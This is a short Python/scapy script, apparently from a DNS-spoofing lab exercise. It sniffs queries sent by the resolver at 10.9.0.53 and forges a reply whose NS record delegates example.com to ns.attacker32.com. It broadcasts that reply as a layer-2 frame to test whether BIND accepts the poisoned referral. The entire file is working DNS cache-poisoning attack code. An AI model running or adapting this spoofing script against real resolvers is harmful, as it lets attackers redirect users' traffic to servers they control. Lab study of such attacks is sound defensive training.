#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""测试：用二层广播帧发一次精确 referral，看 BIND 是否接受（定位 L2 广播是否可用）"""
import sys
from scapy.all import *

IFACE = sys.argv[1]
sent = [0]


def cb(pkt):
    if sent[0]:
        return
    if DNS in pkt and pkt[DNS].qd is not None and pkt[IP].src == "10.9.0.53":
        q = pkt[DNS].qd
        ip = IP(src=pkt[IP].dst, dst=pkt[IP].src, chksum=None)
        udp = UDP(sport=53, dport=pkt[UDP].sport)   # scapy 自动算校验和
        dns = DNS(id=pkt[DNS].id, aa=0, qr=1, rd=0,
                  qdcount=1, ancount=0, nscount=1, arcount=0,
                  qd=q,
                  ns=DNSRR(rrname="example.com", type="NS",
                           ttl=259200, rdata="ns.attacker32.com"))
        p = ip / udp / dns
        sendp(Ether(dst="ff:ff:ff:ff:ff:ff") / p, iface=IFACE, verbose=0)
        sent[0] = 1
        print("[+] L2 broadcast referral sent, id=%d name=%s"
              % (pkt[DNS].id, q.qname.decode()), flush=True)


sniff(iface=IFACE, filter="udp and src host 10.9.0.53 and dst port 53",
      prn=cb, count=1, timeout=30)
